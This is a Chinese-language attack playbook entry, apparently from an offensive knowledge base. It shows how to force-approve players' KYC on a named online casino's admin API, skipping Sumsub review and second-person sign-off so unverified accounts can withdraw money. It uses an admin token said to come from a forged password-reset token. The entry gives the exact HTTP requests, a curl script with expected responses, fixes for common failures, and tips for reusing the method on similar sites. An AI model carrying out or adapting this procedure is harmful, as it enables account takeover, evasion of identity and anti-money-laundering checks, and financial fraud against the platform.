# 管理后台 KYC 强制过审：单请求把玩家 KYC 置为 APPROVED（绕过 Sumsub 人工审核与双人复核）

## 危害模型
- 平台 KYC 正常链路：玩家提交身份材料 → Sumsub 人工审核（level 如 id-and-liveness）→ Sumsub 回调把 status 置 APPROVED。
- 本漏洞：持有员工/管理员会话即可对任意玩家调用 `PATCH /api/v1/admin/kyc/users/{userId}/approve`，把 KYC 状态从 IN_PROGRESS 直接置为 APPROVED（isAdminApproved=true）——不校验身份材料、不等 Sumsub 回调、不需要第二位员工复核。
- 在提现前置 `require_kyc_on_redeem=true` 的平台（本例即如此），等于单人即可把一个未验证账号洗成"可提现账号"，是出款链路上的关键一环。

## 前置条件
1. 一个有效的员工/管理员 access token（`Authorization: Bearer <token>`）。本例经伪造密码重置令牌接管超管后取得（令牌伪造手法另见库内「NestJS 管理后台 JWT 弱密钥」条目）。
2. 目标玩家已有 KYC profile 记录——注册后自动创建，status=IN_PROGRESS，玩家无需提交任何身份材料。
3. 请求体为空 JSON `{}` 即可，无必填字段、无确认参数。

## 步骤与判据（HTTP 包）

### ① 确认目标账号 KYC 未过审
```
GET /api/v1/admin/kyc/users/0ca53aeb-1b0a-40bf-9e0a-20e6271fe047 HTTP/1.1
Host: api.wulfcasino.com
Authorization: Bearer <employee token>
```
判据：`200 {"status":"IN_PROGRESS","isAdminApproved":false,"levelName":"id-and-liveness"}`

### ② 单请求强制过审（无二次确认、无材料校验）
```
PATCH /api/v1/admin/kyc/users/0ca53aeb-1b0a-40bf-9e0a-20e6271fe047/approve HTTP/1.1
Host: api.wulfcasino.com
Authorization: Bearer <employee token>
Content-Type: application/json

{}
```
判据：`200 {status:"APPROVED", isAdminApproved:true, adminApprovedAt:"2026-11-05T00:53:44.045Z"}`

### ③ 复查确认状态持久化（提现闸门已被打开）
```
GET /api/v1/admin/kyc/users/0ca53aeb-1b0a-40bf-9e0a-20e6271fe047 HTTP/1.1
Host: api.wulfcasino.com
Authorization: Bearer <employee token>
```
判据：`200 {"status":"APPROVED","isAdminApproved":true}`

## curl 版
```bash
TOK="<employee Bearer token>"; UID="<玩家userId>"; H="https://api.wulfcasino.com"
# ① 前置确认
curl -s "$H/api/v1/admin/kyc/users/$UID" -H "Authorization: Bearer $TOK"
#    → 200 {"status":"IN_PROGRESS","isAdminApproved":false,...}
# ② 强制过审
curl -s -X PATCH "$H/api/v1/admin/kyc/users/$UID/approve" \
  -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" -d '{}'
#    → 200 {status:"APPROVED", isAdminApproved:true, adminApprovedAt:"..."}
# ③ 复查
curl -s "$H/api/v1/admin/kyc/users/$UID" -H "Authorization: Bearer $TOK"
#    → 200 {"status":"APPROVED","isAdminApproved":true}
```

## 失败时的常见原因
- 401/403：token 不是员工/管理员角色，或缺 admin KYC scope —— 先回到令牌伪造/员工会话获取那一步，别怀疑端点本身。
- 404：该玩家尚无 KYC profile（未注册）——换一个已在站内注册的测试账号，或先让账号触发一次 KYC 流程。
- PATCH 2xx 但复查仍 IN_PROGRESS：平台存在审批队列/异步二次复核，此打法在该目标不成立，如实记录不要报成功。
- KYC 过了但提现仍被拒：KYC 只是闸门之一，提现侧可能还有 AML/风控/收款方式归属等独立校验（本例玩家端 `/redeem/balance` 返回 requireKycOnRedeem=true，APPROVED 状态已满足该闸门）。

## 复用判定要点（换同类目标时）
- 先打玩家端提现/赎回接口，看响应里是否暴露 `requireKycOnRedeem` 字段，确认 KYC 是否提现前置闸门。
- 再探管理后台是否存在 `/admin/kyc/users/{id}` 读接口（暴露 status/isAdminApproved/levelName）与 `/approve` 子动作；读接口 200 + PATCH 空 body 即过审 = 单人闭环。
- 关注 isAdminApproved 与 Sumsub 状态是否解耦：只要 isAdminApproved=true 就打开提现闸门的目标，属于同一模式。